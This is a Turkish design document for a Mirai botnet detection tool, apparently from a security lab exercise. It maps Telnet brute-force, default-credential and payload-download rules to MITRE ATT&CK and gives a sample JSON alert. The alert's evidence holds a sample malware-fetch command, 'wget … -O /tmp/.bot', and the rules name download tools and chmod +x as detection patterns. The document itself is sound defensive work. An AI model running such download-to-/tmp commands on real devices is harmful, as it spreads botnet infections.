# Olay 4 (Mirai) - Tespit Aracı Tasarımı (3. Gün)

## 1. Genel Mimari
Tespit aracı (mirai_detector.py), Python tabanlı olarak hem çevrimdışı .pcap dosyalarını hem de canlı ağ arayüzlerini analiz edecek şekilde tasarlanmıştır.

Veri Akışı:
Ağ Trafiği (.pcap / Canlı Arayüz) -> Paket Ayrıştırıcı (Telnet & HTTP) -> Durum Takipçisi (State Tracker) -> Korelasyon ve Kural Motoru -> JSON Alarm Üretici

## 2. Tespit Kuralları ve MITRE ATT&CK Eşleşmesi

* RULE-01 (T1110 - Brute Force): Aynı kaynak IP'den hedef Port 23'e gelen trafikte kayan zaman penceresi içinde >= 2 adet 'Login incorrect' yanıtı gözlemlenmesi.
* RULE-02 (T1078.001 - Default Accounts): Başarısız denemelerin ardından başarılı oturum açılması (sunucu yanıtında 'Welcome', '#' veya '$' istemi görülmesi) ve bilinen Mirai varsayılan kimlik bilgilerinin kullanılması.
* RULE-03 (T1105 - Ingress Tool Transfer): Başarılı Telnet oturumu sonrasında hedef cihaz üzerinde wget, tftp veya curl komutlarının çalıştırılması, /tmp dizinine yazma veya chmod +x çalıştırılması.
* RULE-04 (Kill Chain Korelasyonu): Aynı kaynak IP için RULE-01 + RULE-02 + RULE-03 adımlarının sırayla gerçekleşmesi durumunda CRITICAL seviyesinde Mirai enfeksiyon alarmı üretilmesi.

## 3. Atlatma (Evasion) Direnci (7. Gün Hazırlığı)
* Yavaşlatma Direnci: Kayan zaman penceresi (sliding window) kullanılarak yavaşlatılmış brute-force denemeleri yakalanır.
* Alternatif Payload Direnci: Sabit dosya adı (mirai.arm7) yerine indirme araçları (wget/curl/tftp), hedef dizinler (/tmp, /var/run) ve çalıştırma yetkisi (chmod +x) izlenir.
* Paket Parçalama Direnci: TCP akışı birleştirilerek (stream reassembly) karakter bazlı gönderilen Telnet komutları bütün olarak analiz edilir.

## 4. Örnek Alarm Çıktısı (JSON Formatı)
{
  "timestamp": "2026-12-23T21:47:12Z",
  "alert_id": "MIRAI-CHAIN-001",
  "severity": "CRITICAL",
  "rule_triggered": "RULE-04: Mirai Infection Kill Chain",
  "mitre_attack": ["T1110", "T1078.001", "T1105"],
  "source_ip": "172.28.0.20",
  "target_ip": "172.28.0.10",
  "evidence": {
    "failed_logins": 2,
    "compromised_user": "admin",
    "payload_command": "wget http://172.28.0 -O /tmp/.bot"
  }
}
